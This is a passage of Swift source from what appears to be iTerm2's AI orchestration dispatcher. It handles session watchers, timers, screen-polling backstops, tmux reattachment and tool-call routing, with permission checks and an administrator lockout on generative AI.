            // workgroup and role names derive from the old session, so they
            // name a workgroup the snapshot no longer lists. Take them from the
            // new session, as list_workgroups does, so list_watches and
            // status_update match what the model sees. The pane's window
            // opens before the pane has its name (it is a blank " " until
            // tmux reports the title), so keep the old names over a blank one.
            if let context = WorkgroupIntrospection.context(for: session) {
                watchers[i].workgroupID = context.workgroupID
                watchers[i].workgroupName = Self.reboundName(context.workgroupName,
                                                             previous: watchers[i].workgroupName)
                watchers[i].roleID = context.roleID
                watchers[i].roleName = Self.reboundName(context.roleName,
                                                        previous: watchers[i].roleName)
            }
            // Seed from the session itself rather than a lookup by its new
            // stableID, so the first status it posts is never a transition. A
            // reattached pane has no tab status until its program reports
            // again, so this seeds .idle even if that program was working.
            if sessionStateHistory[session.stableID] == nil {
                sessionStateHistory[session.stableID] = Self.seedState(for: session)
            }
            rebound.append(watchers[i])
        }
        let reboundIDs = Set(rebound.map { $0.watcherID })
        pendingTmuxWatcherIDs = Set(pendingTmuxWatchers().map { $0.watcherID }).subtracting(reboundIDs)
        // While held, a watcher can't be found by register_watch's dedup (its
        // sessionGUID is stale), so the agent may have registered the same watch
        // on the reattached pane. Keep that one and quietly discard the held
        // copy rather than fire twice.
        let duplicates = rebound.filter { held in
            watchers.contains { live in
                !reboundIDs.contains(live.watcherID)
                    && live.targets(stableID: held.sessionGUID, guid: held.sessionGUID)
                    && live.effectiveMode == held.effectiveMode
                    && live.targetState == held.targetState
                    && live.condition == held.condition
            }
        }
        if !duplicates.isEmpty {
            let duplicateIDs = Set(duplicates.map { $0.watcherID })
            watchers.removeAll { duplicateIDs.contains($0.watcherID) }
            for id in duplicateIDs {
                removeWatcherAuxiliaries(watcherID: id)
            }
            rebound.removeAll { duplicateIDs.contains($0.watcherID) }
            RLog("[Orchestrator \(chatID)] discarded \(duplicates.count) re-bound tmux pane watcher(s) already registered again on the reattached pane")
        }
        if !rebound.isEmpty || !duplicates.isEmpty {
            persistWatchers()
        }
        if !rebound.isEmpty {
            RLog("[Orchestrator \(chatID)] re-bound \(rebound.count) tmux pane watcher(s) to their reattached sessions")
            rearmRestoredWatchers(rebound)
        }
        if pendingTmuxWatcherIDs.isEmpty {
            stopObservingTmuxReattach()
        }
    }

    @MainActor
    private func tmuxSessionDetached(_ tmuxSessionGUID: String?) {
        if tornDown { return }
        guard let tmuxSessionGUID else { return }
        let detached = pendingTmuxWatchers().filter { $0.tmuxPane?.tmuxSessionGUID == tmuxSessionGUID }
        guard !detached.isEmpty else { return }
        pendingTmuxWatcherIDs.subtract(detached.map { $0.watcherID })
        dropWatchers(detached) { watcher in
            "Watch dropped after iTerm2 restart: the tmux session showing \(Self.watcherTargetLabel(role: watcher.roleName, workgroup: watcher.workgroupName, workgroupID: watcher.workgroupID)) detached before its pane was restored."
        }
        if pendingTmuxWatcherIDs.isEmpty {
            stopObservingTmuxReattach()
        }
    }

    @MainActor
    private func tmuxReattachDeadlinePassed() {
        if tornDown { return }
        let expired = pendingTmuxWatchers()
        pendingTmuxWatcherIDs.removeAll()
        stopObservingTmuxReattach()
        dropWatchers(expired) { watcher in
            "Watch dropped after iTerm2 restart: the tmux pane for \(Self.watcherTargetLabel(role: watcher.roleName, workgroup: watcher.workgroupName, workgroupID: watcher.workgroupID)) did not reattach."
        }
    }

    @MainActor
    private func stopObservingTmuxReattach() {
        for observer in tmuxObservers {
            NotificationCenter.default.removeObserver(observer)
        }
        tmuxObservers.removeAll()
    }

    // Compute the seed value for sessionStateHistory. state(for:) returns
    // .unknown when session.tabStatus is nil; the notification handler
    // always computes via state(forTabStatus:), which falls back to .idle
    // when statusText is empty. Without this normalization, seeding
    // .unknown and then receiving the first tabStatus event (computed as
    // .idle by the handler) would register as a real transition and fire
    // every idle-targeted watcher on that session.
    @MainActor
    private static func seedState(for session: PTYSession) -> SessionState {
        let state = WorkgroupIntrospection.state(for: session)
        return state == .unknown ? .idle : state
    }

    // The administrator lockout (GenerativeAIAllowed). Every watcher event
    // starts an agent turn that sends the chat to the LLM, so nothing that
    // fires a watcher may wake the agent while it is off.
    private static var generativeAIAllowed: Bool {
        iTermAdvancedSettingsModel.generativeAIAllowed()
    }

    @MainActor
    private func publishStatusUpdate(watcher: WorkgroupWatcher,
                                     reason: StatusUpdate.Reason,
                                     stateReached: String,
                                     detail: String) {
        // A watcher registered with notify_user delivers its own push when
        // its goal is reached: the model proved unreliable at deciding to
        // notify after the fact, so the user's registration-time intent is
        // honored mechanically. Drops/timeouts are not the asked-for event
        // and stay chat-only.
        var pushed: Bool?
        if watcher.notifyUser == true,
           reason == .stateReached || reason == .conditionMet || reason == .timerFired {
            if CompanionChatMuteRegistry.isMuted(chatID: chatID) {
                RLog("[Orchestrator \(chatID)] watcher push suppressed: chat is muted")
                pushed = false
            } else if CompanionPushRegistry.canNotify {
                let title = Self.isSyntheticWorkgroup(id: watcher.workgroupID)
                    ? watcher.roleName
                    : "\(watcher.workgroupName): \(watcher.roleName)"
                let body = detail
                Task {
                    do {
                        try await CompanionPushSender.send(title: title, body: body)
                    } catch {
                        RLog("Orchestrator dispatcher: watcher push failed: \(error)")
                    }
                }
                pushed = true
            } else {
                pushed = false
            }
        }
        // Under the administrator lockout nothing may wake the agent. Callers
        // whose fire could happen later (timers, tab-status and screen-poll
        // results) keep their watcher dormant and never get here, so no push
        // goes out for them either; it is sent when the watcher fires once AI
        // is allowed again. Events that end a watch for good (a session
        // ending, a watch dropped at restart) are lost.
        guard Self.generativeAIAllowed else {
            RLog("[Orchestrator \(chatID)] status_update \(reason) for watcher \(watcher.watcherID) not published: generative AI is disallowed by the administrator")
            return
        }
        // Screen age at fire time: lets the agent distinguish a fresh
        // transition (screen changed seconds ago, likely mid-workflow)
        // from a long-quiet session, without a get_screen_contents
        // round trip.
        let screenLastChanged = sessionByGUID(watcher.sessionGUID).flatMap {
            WorkgroupIntrospection.screenAgeDescription(for: $0)
        }
        let payload = StatusUpdate(
            watcherID: watcher.watcherID,
            workgroupID: watcher.workgroupID,
            workgroupName: watcher.workgroupName,
            roleID: watcher.roleID,
            roleName: watcher.roleName,
            reason: reason,
            stateReached: stateReached,
            timestamp: Date(),
            detail: detail,
            pushed: pushed,
            screenLastChanged: screenLastChanged)
        do {
            try broker?.publishMessageFromUser(
                chatID: chatID,
                content: .watcherEvent(payload))
        } catch {
            RLog("Orchestrator dispatcher: failed to publish status_update: \(error)")
        }
    }

    // MARK: - Screen-observation watchers

    // Spin up a headless AI poller for a statusless session and track it
    // by watcherID. The closures hold the dispatcher weakly so a running
    // poller never keeps a torn-down dispatcher alive.
    @MainActor
    private func startScreenPoll(for watcher: WorkgroupWatcher) {
        // Screen polling reads the session screen; a session-bound chat needs
        // View Contents. doRegisterWatch already validated this for new watches,
        // but reconcilePersistedWatchers restarts pollers after a relaunch when
        // the permission may since have been revoked. Fail closed: don't read.
        guard watcherReadsPermitted(watcher) else {
            RLog("[Orchestrator \(chatID)] screen-poll watcher \(watcher.watcherID) not started: a required read is not permitted for this chat")
            return
        }
        // The poller judges the screen with an LLM.
        guard Self.generativeAIAllowed else {
            RLog("[Orchestrator \(chatID)] screen-poll watcher \(watcher.watcherID) not started: generative AI is disallowed by the administrator")
            return
        }
        let id = watcher.watcherID
        let guid = watcher.sessionGUID
        let poller = ScreenWatchPoller(
            watcher: watcher,
            sessionProvider: { [weak self] in self?.sessionByGUID(guid) },
            // Stop (and drop) if EITHER required read is revoked mid-run -- screen
            // (View Contents) or, for a statusless target_state watch, state (Check
            // Terminal State). Covers the non-routed global-default-flip path.
            mayRead: { [weak self] in self?.watcherReadsPermitted(watcher) ?? false },
            onReached: { [weak self] in
                self?.screenPollFinished(watcherID: id, timedOut: false)
            },
            onTimedOut: { [weak self] in
                self?.screenPollFinished(watcherID: id, timedOut: true)
            },
            onPermissionLost: { [weak self] in
                self?.dropScreenPollWatcherForRevokedRead(watcherID: id)
            })
        screenPollers[id] = poller
        poller.start()
    }

    // Arm the screen-observation backstop for a tab-status watcher.
    // Idempotent per watcherID. The timer Task waits for the session's
    // screen to go quiet (no textViewDidFindDirtyRects) for
    // tabStatusEscalationDelay, then takes ONE screenshot and asks the model
    // whether the target state has been reached:
    //   - reached: fire the watch (via the shared screen-poll completion).
    //   - not yet: the reported status may be legitimately "working" (a
    //     silent computation can leave the screen static); wait another
    //     interval and check once more. This is a slow single-check cadence,
    //     not a continuous poll, so a long-running task isn't billed a model
    //     round-trip every few seconds.
    // Fresh output keeps resetting the quiet clock, so an actively-updating
    // session never triggers a screenshot. The tab-status subscription stays
    // armed throughout: if the status transition does arrive,
    // handle(tabStatusNotification:) removes the watcher and cancels this
    // timer (and any in-flight check) via removeWatcherAuxiliaries, so the
    // backstop never fires after the watch is already resolved.
    //
    // No-op for two kinds of watcher, so callers don't have to pre-filter:
    //   - Non-tab-status (.screenPoll) watchers already run their own
    //     continuous poller in screenPollers[id]; arming here would let
    //     runSingleScreenCheck overwrite that slot and orphan the running
    //     poller. doStartCodeReview can reach this with a .screenPoll watcher
    //     it dedup-matched (a register_watch made before the session emitted
    //     its first cc-status), so the guard is load-bearing, not cosmetic.
    //   - .working targets: the backstop only fires after the screen has been
    //     QUIET for a while, which is evidence the session is idle, not
    //     working. A quiet-screen screenshot could never confirm activity, so
    //     there is nothing to escalate; the tab-status transition stays the
    //     only trigger.
    @MainActor
    private func armScreenEscalation(for watcher: WorkgroupWatcher) {
        guard watcher.effectiveMode == .tabStatus else { return }
        guard watcher.targetState != .working else { return }
        // The backstop reads the screen; a session-bound chat needs View
        // Contents (and, under Ask, this watcher's consent -- see mayReadScreen).
        // Skipping it leaves the watch on tab-status only (still fires on the
        // reported transition), never reading a screen the user hasn't permitted.
        // Covers both the register path and reconcile re-arm.
        guard mayReadScreen(for: watcher) else { return }
        let id = watcher.watcherID
        // A watcher held for its tmux pane to reattach has no session yet; its
        // escalation task would exit at once yet keep its slot, and the re-arm
        // after rebind would then be refused. Rebinding arms it.
        guard !pendingTmuxWatcherIDs.contains(id) else { return }
        guard escalationTimers[id] == nil else { return }
        escalationTimers[id] = Task { @MainActor [weak self] in
            await self?.runScreenEscalation(watcherID: id)
        }
    }

    @MainActor
    private func runScreenEscalation(watcherID id: String) async {
        let delay = Self.tabStatusEscalationDelay
        let interval = UInt64(delay * 1_000_000_000)
        // The screen-change stamp at our most recent screenshot check. While
        // the screen stays on this stamp a re-check would read byte-for-byte
        // identical contents and return the same verdict, so we skip it until
        // a fresh dirty-rect advances the stamp.
        var lastCheckedStamp: TimeInterval?
        while !Task.isCancelled {
            // Still an active, unfired tab-status watcher on a live session?
            guard let watcher = watchers.first(where: { $0.watcherID == id }) else {
                return
            }
            guard let session = sessionByGUID(watcher.sessionGUID) else {
                // Session gone; the terminate handler owns watcher cleanup.
                return
            }
            // Stop escalating if the chat's screen-read permission was revoked
            // mid-watch. The tab-status trigger doesn't read the screen and
            // stays armed, so the watch keeps working on a reported transition.
            // Clear our own timer slot before returning: this self-return has no
            // external caller (unlike screenPollFinished / tab-status fire /
            // unregister, which call removeWatcherAuxiliaries). A stale entry here
            // would make armScreenEscalation's `escalationTimers[id] == nil` guard
            // refuse to re-arm the backstop after View Contents is granted again.
            guard mayReadScreen(for: watcher) else {
                escalationTimers.removeValue(forKey: id)
                return
            }
            // Active output resets the quiet clock (textViewDidFindDirtyRects),
            // so a working session keeps us here and never bills a check. This
            // is the "restart the timer on input" behavior: every screen
            // change pushes the screenshot back to last-change + delay.
            let quiet = session.timeSinceScreenContentsLastChanged
            if quiet < delay {
                let remaining = max(1, delay - quiet)
                try? await Task.sleep(nanoseconds: UInt64(remaining * 1_000_000_000))
                continue
            }
            // Screen has been quiet long enough. If it hasn't changed since
            // our last check, the verdict is unchanged too: wait (cheaply,
            // no model call) for the next change instead of re-asking.
            let stamp = session.screenContentsLastChangedAt
            if lastCheckedStamp == stamp {
                try? await Task.sleep(nanoseconds: interval)
                continue
            }
            // The check asks an LLM. Under the administrator lockout, wait
            // without recording this screen as judged, so it is checked once
            // AI is allowed again.
            guard Self.generativeAIAllowed else {
                try? await Task.sleep(nanoseconds: interval)
                continue
            }
            DLog("Orchestrator dispatcher: tab-status watcher \(id) "
                 + "(\(watcher.roleName) in \(watcher.workgroupName)) has had a "
                 + "quiet screen for \(Int(quiet))s without a status transition; "
                 + "confirming state from a screenshot.")
            let reached = await runSingleScreenCheck(for: watcher)
            if Task.isCancelled { return }
            if reached {
                // Resolve through the shared completion path (removal,
                // persistence, aux teardown, status_update with the
                // escalation-flavored detail).
                screenPollFinished(watcherID: id, timedOut: false)
                return
            }
            // Not yet. Remember the screen we just judged so we don't re-judge
            // the same contents, and wait a full interval before looking
            // again. Capturing the pre-check stamp is conservative: any change
            // during the check advances the stamp and forces a fresh judgement
            // next time rather than risking a missed transition.
            lastCheckedStamp = stamp
            DLog("Orchestrator dispatcher: screenshot for watcher \(id) shows "
                 + "the target is not reached yet; will re-check when its "
                 + "screen next changes.")
            try? await Task.sleep(nanoseconds: interval)
        }
    }

    // Take a single screenshot judgement for an escalated watcher. The
    // poller is parked in screenPollers for the call's duration so
    // removeWatcherAuxiliaries can abort the in-flight model request if the
    // watch fires or is dropped mid-check.
    @MainActor
    private func runSingleScreenCheck(for watcher: WorkgroupWatcher) async -> Bool {
        // The check asks an LLM to judge the screen.
        guard Self.generativeAIAllowed else {
            return false
        }
        let id = watcher.watcherID
        let guid = watcher.sessionGUID
        let poller = ScreenWatchPoller(
            watcher: watcher,
            sessionProvider: { [weak self] in self?.sessionByGUID(guid) },
            // Fail closed like the continuous poller: checkOnce re-checks this
            // before reading, so it can't screenshot a session whose View
            // Contents was revoked, even if a future refactor inserts a suspension
            // point between runScreenEscalation's guard and this read.
            mayRead: { [weak self] in self?.mayReadScreen(for: watcher) ?? false })
        screenPollers[id] = poller
        let reached = await poller.checkOnce()
        // Only clear our own entry; a concurrent teardown may have already
        // removed (and cancelled) it.
        if screenPollers[id] === poller {
            screenPollers.removeValue(forKey: id)
        }
        return reached
    }

    // MARK: - Timer watchers

    // Register a fire-once timer. Unlike register_watch it targets no session and
    // reads nothing, so there is no permission gate and no dedup on a session --
    // each call schedules an independent fire. Validates that exactly one of
    // delay_seconds / fire_at was supplied and that it lands in a sane future
    // window, then builds a .timer watcher, persists it, and arms its fire task.
    @MainActor
    private func doRegisterTimer(_ args: RegisterTimerArgs) async throws -> OrchestratorResult {
        let now = Date()
        let fireDate = try Self.resolveTimerFireDate(
            delaySeconds: args.delaySeconds, fireAt: args.fireAt, now: now)
        let trimmedNote = args.note?.trimmingCharacters(in: .whitespacesAndNewlines)
        let note = (trimmedNote?.isEmpty == false) ? trimmedNote : nil
        // A synthetic workgroup ID (isSyntheticWorkgroup == true) so status_update
        // labels/push titles read as just "Timer", not "Timer in <workgroup>".
        let watcher = WorkgroupWatcher(
            watcherID: UUID().uuidString,
            sessionGUID: "",
            workgroupID: WorkgroupIntrospection.syntheticWorkgroupIDPrefix + "timer",
            workgroupName: "Timer",
            roleID: "timer",
            roleName: "Timer",
            targetState: nil,
            registeredAt: now,
            mode: .timer,
            condition: nil,
            notifyUser: args.notifyUser,
            fireDate: fireDate,
            note: note)
        watchers.append(watcher)
        persistWatchers()
        armTimer(for: watcher)
        return .watcherRegistered(Self.description(of: watcher))
    }

    // Arm (or re-arm) a timer's fire task. Idempotent per watcherID so a reconcile
    // re-arm can't double-fire. Fires immediately when fireDate is already past
    // (an overdue timer whose window elapsed while iTerm2 was not running).
    @MainActor
    private func armTimer(for watcher: WorkgroupWatcher) {
        guard watcher.effectiveMode == .timer, let fireDate = watcher.fireDate else { return }
        let id = watcher.watcherID
        guard timerTasks[id] == nil else { return }
        timerTasks[id] = Task { @MainActor [weak self] in
            // Sleep to fireDate in bounded chunks, re-reading the wall clock each
            // wake. Task.sleep measures process-active time, not wall time, so a
            // span the Mac spent asleep is corrected on the next tick rather than
            // overshooting by the whole remaining duration.
            while !Task.isCancelled {
                let remaining = fireDate.timeIntervalSinceNow
                if remaining <= 0 { break }
                let chunk = min(remaining, Self.timerPollCap)
                try? await Task.sleep(nanoseconds: UInt64(chunk * 1_000_000_000))
            }
            guard let self, !Task.isCancelled else { return }
            self.fireTimer(watcherID: id)
        }
    }

    // Test seam: the fire task armed for a timer, so a test can await it
    // instead of waiting on a clock.
    @MainActor
    func timerTaskForTesting(watcherID: String) -> Task<Void, Never>? {
        timerTasks[watcherID]
    }

    // Test seam: whether a tab-status watcher's screen-escalation backstop is armed.
    @MainActor
    func escalationTimerForTesting(watcherID: String) -> Task<Void, Never>? {
        escalationTimers[watcherID]
    }

    // A timer reached its fire time: drop it, persist, and publish the
    // timerFired status_update that wakes an agent turn.
    @MainActor
    private func fireTimer(watcherID id: String) {
        guard let watcher = watchers.first(where: { $0.watcherID == id }) else { return }
        // An administrator disabled generative AI (GenerativeAIAllowed) after
        // the timer was registered. Firing would send the chat to the LLM, so
        // leave the timer persisted but dormant instead of deleting it; the
        // next launch re-arms it and it fires then if AI is allowed again.
        guard Self.generativeAIAllowed else {
            RLog("[Orchestrator \(chatID)] timer \(id) not fired: generative AI is disallowed by the administrator")
            timerTasks.removeValue(forKey: id)
            return
        }
        watchers.removeAll { $0.watcherID == id }
        persistWatchers()
        removeWatcherAuxiliaries(watcherID: id)
        let at = Self.iso8601.string(from: watcher.fireDate ?? Date())
        var detail = "Timer fired (it was scheduled for \(at))."
        if let note = watcher.note, !note.isEmpty {
            detail += " You noted: \(note). Carry that out now."
        } else {
            detail += " Carry out whatever you scheduled it for."
        }
        publishStatusUpdate(
            watcher: watcher,
            reason: .timerFired,
            stateReached: "",
            detail: detail)
    }

    // Validate the register_timer time arguments and resolve the absolute fire
    // instant. Pure and time-injectable (pass `now`) so it's unit-testable
    // without a live dispatcher, mirroring resolveWatchTarget. Enforces exactly
    // one of delay_seconds / fire_at, a positive/future time, and the 30-day cap;
    // throws a model-facing OrchestratorError otherwise.
    static func resolveTimerFireDate(delaySeconds: Double?,
                                     fireAt: String?,
                                     now: Date) throws -> Date {
        if (delaySeconds == nil) == (fireAt == nil) {
            throw OrchestratorError.malformedArgs(reason:
                "Supply exactly one of delay_seconds (fire this many seconds from now) "
                + "or fire_at (an absolute ISO-8601 time).")
        }
        if let delay = delaySeconds {
            guard delay.isFinite, delay > 0 else {
                throw OrchestratorError.malformedArgs(reason:
                    "delay_seconds must be a positive number of seconds.")
            }
            guard delay <= maxTimerDelay else {
                throw OrchestratorError.malformedArgs(reason:
                    "delay_seconds is too large; the maximum is 30 days (\(Int(maxTimerDelay)) seconds).")
            }
            return now.addingTimeInterval(delay)
        }
        let raw = (fireAt ?? "").trimmingCharacters(in: .whitespacesAndNewlines)
        guard let parsed = parseISO8601(raw) else {
            throw OrchestratorError.malformedArgs(reason:
                "fire_at could not be parsed as an ISO-8601 date-time with a timezone offset "
                + "(e.g. \u{201C}2026-09-07T17:00:00-07:00\u{201D}). The current time is \(iso8601.string(from: now)).")
        }
        guard parsed > now else {
            throw OrchestratorError.malformedArgs(reason:
                "fire_at is not in the future. The current time is \(iso8601.string(from: now)); pick a later time or use delay_seconds.")
        }
        guard parsed.timeIntervalSince(now) <= maxTimerDelay else {
            throw OrchestratorError.malformedArgs(reason:
                "fire_at is too far in the future; the maximum is 30 days from now.")
        }
        return parsed
    }

    // Parse an ISO-8601 date-time, tolerating both fractional and whole seconds.
    private static func parseISO8601(_ s: String) -> Date? {
        if s.isEmpty { return nil }
        let withFraction = ISO8601DateFormatter()
        withFraction.formatOptions = [.withInternetDateTime, .withFractionalSeconds]
        if let d = withFraction.date(from: s) { return d }
        let plain = ISO8601DateFormatter()
        plain.formatOptions = [.withInternetDateTime]
        return plain.date(from: s)
    }

    // Tear down every piece of auxiliary machinery attached to a watcher:
    // its escalation timer and any screen poller. Called from each path that
    // removes a watcher from the list (tab-status fire, screen-poll fire,
    // session terminate, unregister). An escalated tab-status watcher has
    // both, and whichever firing path wins must stop the other so it can't
    // fire again or keep polling/billing.
    @MainActor
    private func removeWatcherAuxiliaries(watcherID: String) {
        if let timer = escalationTimers.removeValue(forKey: watcherID) {
            timer.cancel()
        }
        if let task = timerTasks.removeValue(forKey: watcherID) {
            task.cancel()
        }
        cancelScreenPoller(watcherID: watcherID)
    }

    // Terminal callback from a poller: it either decided the target was
    // reached or gave up at the time cap. Drop the watcher and poller and
    // publish the matching status_update. Routing through the dispatcher
    // (rather than letting the poller touch the broker) keeps the watcher
    // list the single owner of watcher lifecycle.
    @MainActor
    private func screenPollFinished(watcherID: String, timedOut: Bool) {
        screenPollers.removeValue(forKey: watcherID)
        // Reporting the result would wake the agent (an LLM request). Keep the
        // watcher persisted but dormant; the next launch restarts its poller.
        guard Self.generativeAIAllowed else {
            RLog("[Orchestrator \(chatID)] screen-poll watcher \(watcherID) result not reported: generative AI is disallowed by the administrator")
            // An escalation task that called us is ending; clear its slot so
            // the backstop can be armed again. Not cancelled: it may be the
            // caller.
            escalationTimers.removeValue(forKey: watcherID)
            return
        }
        guard let watcher = watchers.first(where: { $0.watcherID == watcherID }) else {
            return
        }
        watchers.removeAll { $0.watcherID == watcherID }
        persistWatchers()
        // The escalation timer (if this was an escalated tab-status watcher)
        // already fired to start this poller; clear its slot defensively.
        removeWatcherAuxiliaries(watcherID: watcherID)
        if timedOut {
            publishStatusUpdate(
                watcher: watcher,
                reason: .watchTimedOut,
                stateReached: "",
                detail: "Watch timed out: \(Self.watcherTargetLabel(role: watcher.roleName, workgroup: watcher.workgroupName, workgroupID: watcher.workgroupID)) "
                    + "did not reach \(watcher.goalDescription) after "
                    + "\(ScreenWatchPoller.deadlineDescription) of watching its screen. "
                    + "Check it with get_screen_contents, "
                    + "or register_watch again to keep waiting.")
        } else if let condition = watcher.condition {
            publishStatusUpdate(
                watcher: watcher,
                reason: .conditionMet,
                stateReached: "",
                detail: "\(Self.watcherTargetLabel(role: watcher.roleName, workgroup: watcher.workgroupName, workgroupID: watcher.workgroupID)) met the watched "
                    + "condition '\(condition)' (detected by screen observation).")
        } else {
            // A state (target_state) watch reports the session's state. If Check
            // Terminal State was revoked since the poller started -- including via
            // a non-routed global-default flip that never triggered regate -- do
            // not leak it: report a drop instead of the state. This is the
            // screen-poll counterpart to the tab-status fire-time gate, and covers
            // both a statusless .screenPoll state watch and a .tabStatus watch that
            // escalated to a screen poll. (The screen reads themselves were gated
            // by the poller's mayRead; this gates the STATE report.)
            guard chatMayReadState() else {
                publishStatusUpdate(
                    watcher: watcher,
                    reason: .watcherDropped,
                    stateReached: "",
                    detail: revokedReadDetail(watcher, afterRestart: false))
                return
            }
            let target = watcher.targetState?.rawValue ?? "unknown"
            // A screen poller on a .tabStatus watcher is the escalation
            // backstop: the session does report status, it was just stale
            // for long enough that we confirmed the state from the screen
            // instead. A .screenPoll watcher's session reports no status at
            // all. The detail spells out which so the agent isn't misled.
            let how = watcher.effectiveMode == .tabStatus
                ? "confirmed by reading the screen; its reported status had "
                    + "stopped updating for several minutes, so the status may "
                    + "have been stale"
                : "detected by screen observation; this session reports no "
                    + "machine-readable status"
            publishStatusUpdate(
                watcher: watcher,
                reason: .stateReached,
                stateReached: target,
                detail: "\(Self.watcherTargetLabel(role: watcher.roleName, workgroup: watcher.workgroupName, workgroupID: watcher.workgroupID)) reached state "
                    + "'\(target)' (\(how)).")
        }
    }

    @MainActor
    private func cancelScreenPoller(watcherID: String) {
        if let poller = screenPollers.removeValue(forKey: watcherID) {
            poller.cancel()
        }
    }

    private func sessionByGUID(_ reference: String) -> PTYSession? {
        // Accepts a session reference (a stableID, or a legacy guid) and
        // dispatches on its form. anySession(forReference:) enumerates ALL
        // sessions including peer-port sessions (Code Review, Diff, any side-pane
        // peer). allSessions() only returns tab/split sessions and silently drops
        // peers, which would mark every Code Review watcher as "dropped after
        // restart" in reconcilePersistedWatchers and would silently skip peer
        // roles in seedState (firing every idle watcher on first tabStatus).
        // Because watchers persist the session's stableID (see watcherKey),
        // resolving by reference is what lets a watcher survive a shell reload.
        return sessionLookup(reference)
    }

    // The reload-durable key a watcher is registered under: the session's
    // stableID, NOT its rotating guid. replaceTerminatedShellWithNewInstance
    // rotates the guid on an in-place shell reload (e.g. a Code Review peer
    // restarting) but keeps the stableID, and sessionByGUID resolves a watcher
    // by reference, so a stableID-keyed watcher follows the reload instead of
    // dying silently once its stored guid goes stale. Store side of the same
    // contract sessionByGUID reads. Not private so a test can pin it.
    static func watcherKey(for session: PTYSession) -> String {
        return session.stableID
    }

    // Resolve the session a register_watch call targets, enforcing the
    // session-vs-orchestration policy:
    //   - Orchestration chats MUST supply an explicit session_guid (copied from
    //     list_workgroups); they can watch any session they can see.
    //   - Session-bound chats can watch ONLY their one linked terminal session.
    //     They omit session_guid, so the target is always the linked session.
    //     An explicit guid is honored only if it matches the linked session
    //     (defense against a model, or a vendor that ignores the schema, emitting
    //     a foreign guid); any other value is rejected rather than silently
    //     letting a confined chat watch an arbitrary session.
    // Empty strings are treated as absent. Throwing + nonisolated so a test can
    // pin the policy without a live dispatcher.
    nonisolated static func resolveWatchTarget(explicit: String?,
                                               orchestrationEnabled: Bool,
                                               linkedTerminal: String?) throws -> String {
        let explicitGuid = (explicit?.isEmpty == false) ? explicit : nil
        if orchestrationEnabled {
            guard let explicitGuid else {
                throw OrchestratorError.malformedArgs(reason:
                    "session_guid is required. Copy it verbatim from a role in list_workgroups.")
            }
            return explicitGuid
        }
        guard let linkedTerminal, !linkedTerminal.isEmpty else {
            throw OrchestratorError.malformedArgs(reason:
                "No session to watch: this chat is not linked to a terminal session.")
        }
        if let explicitGuid, explicitGuid != linkedTerminal {
            throw OrchestratorError.unsupported(reason:
                "This chat can only watch the terminal session it is linked to, not another session. Omit session_guid.")
        }
        return linkedTerminal
    }

    // Human label for a watched target in status_update text. A standalone
    // session is modeled as a synthetic single-session workgroup where the role
    // and workgroup names are identical (both the session name); collapse THAT
    // so the text reads "Terminal reached ..." instead of "Terminal in Terminal
    // reached ...". Keyed on the synthetic workgroup ID, not name equality, so a
    // real workgroup whose role name happens to equal its workgroup name keeps
    // the "role in workgroup" form.
    nonisolated static func watcherTargetLabel(role: String,
                                               workgroup: String,
                                               workgroupID: String) -> String {
        return isSyntheticWorkgroup(id: workgroupID) ? role : "\(role) in \(workgroup)"
    }

    // A synthetic single-session workgroup (a standalone session) vs a real
    // orchestration workgroup, distinguished by the ID prefix rather than any
    // name coincidence.
    nonisolated static func isSyntheticWorkgroup(id: String) -> Bool {
        return id.hasPrefix(WorkgroupIntrospection.syntheticWorkgroupIDPrefix)
    }

    private static let iso8601: ISO8601DateFormatter = {
        let f = ISO8601DateFormatter()
        f.formatOptions = [.withInternetDateTime, .withFractionalSeconds]
        return f
    }()

    // MARK: - Persisted-set write-through

    private func persistClaimedScopes() {
        do {
            try broker?.listModel
                .setClaimedScopes(claimedScopes, forChatID: chatID)
        } catch {
            RLog("Orchestrator dispatcher: failed to persist claimed workgroups: \(error)")
        }
    }

    private func persistWatchers() {
        do {
            try broker?.listModel
                .setWatchers(watchers, forChatID: chatID)
        } catch {
            RLog("Orchestrator dispatcher: failed to persist watchers: \(error)")
        }
    }

    // MARK: - Public entrypoint

    // Called by OrchestratorClient for each tool_use block the agent
    // published as .remoteCommandRequest(.external(...)). Always
    // returns Data; errors are encoded as OrchestratorResult.error
    // rather than thrown so the LLM gets a structured result on every
    // path.
    //
    // Routes by tool-name prefix:
    //   - "session_*": the per-session RemoteCommand surface (mirrors
    //     AITerm's session-bound tools but targeted by raw session
    //     GUID). Decodes per RemoteCommand.Content, gates via the
    //     per-session claim, dispatches on the PTYSession.
    //   - everything else: the workgroup-shaped tools defined in
    //     OrchestratorCommand. Decodes, gates via workgroup claim or
    //     spawn prompt, executes.
    //
    // @MainActor: claimedScopes (read by applyGating /
    // ensureClaim / ensureSessionClaim) and watchers (mutated by
    // command execution paths) are not synchronized. Pinning the
    // entrypoint to the main actor serializes concurrent
    // session_* / workgroup tool calls so two of them can't race on
    // the same Set / Array.
    @MainActor
    func handleToolCall(name: String,
                        jsonArgs: Data,
                        llmMessage: LLM.Message) async -> Data {
        if tornDown {
            return safeEncode(OrchestratorError
                .unsupported(reason:
                    "This chat is no longer in orchestration mode.").asResult)
        }
        if name.hasPrefix("session_") {
            return await handleSessionToolCall(name: name,
                                               jsonArgs: jsonArgs,
                                               llmMessage: llmMessage)
        }
        do {
            let command = try decodeCommand(name: name, jsonArgs: jsonArgs)
            try await applyGating(for: command)
            let result = try await execute(command)
            return try encode(result)
        } catch let error as OrchestratorError {
            return safeEncode(error.asResult)
        } catch {
            return safeEncode(OrchestratorError
                .malformedArgs(reason: error.localizedDescription).asResult)
        }
    }

    // Session-shaped tool dispatch. The wire `name` is
    // "session_<functionName>" matching a RemoteCommand.Content case;
    // we look up the case by functionName, decode the prototype from
    // jsonArgs (with `session_guid` extracted as the target session),
    // gate write-shaped categories on a per-session claim, and call
    // PTYSession.execute. Result string is returned as plain text in
    // a Data buffer (matching how the previous agent-side path
    // returned the response to the LLM).
    @MainActor
    private func handleSessionToolCall(name: String,
                                       jsonArgs: Data,
                                       llmMessage: LLM.Message) async -> Data {
        let rawName = String(name.dropFirst("session_".count))
        guard let content = RemoteCommand.Content.allCases.first(
            where: { $0.functionName == rawName }) else {
            return Data("Error: unknown session tool \(name)".utf8)
        }
        // Defense in depth: these .controlTerminal tools write to the PTY without
        // classification and can submit an arbitrary command (a CR in the text,
        // or Ctrl-U), so they must never run in orchestration mode. They are
        // not registered (see OrchestrationToolProvider.registerSessionTools);
        // reject them here too in case a future change re-adds them.
        switch content {
        case .insertTextAtCursor, .deleteCurrentLine:
            return Data("Error: \(name) is not available in orchestration mode; use send_text (which is safety-checked).".utf8)
        case .getScreenContents:
            // Not registered as a session_* tool (see
